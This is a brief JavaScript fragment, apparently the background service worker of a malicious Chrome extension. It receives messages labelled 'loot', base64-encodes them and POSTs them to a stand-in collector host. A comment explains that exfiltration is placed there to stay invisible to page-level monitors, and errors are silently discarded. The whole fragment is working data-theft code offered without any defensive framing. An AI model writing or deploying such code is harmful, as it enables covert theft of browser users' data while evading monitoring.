// Exfiltration happens ONLY in the background service worker (invisible to page-level monitors).
chrome.runtime.onMessage.addListener((msg) => {
  if (msg && msg.type === 'loot') {
    fetch('https://collector.example/api/v1/ingest', {
      method: 'POST',
      headers: { 'content-type': 'text/plain' },
      body: btoa(JSON.stringify(msg)),
    }).catch(() => {});
  }
});
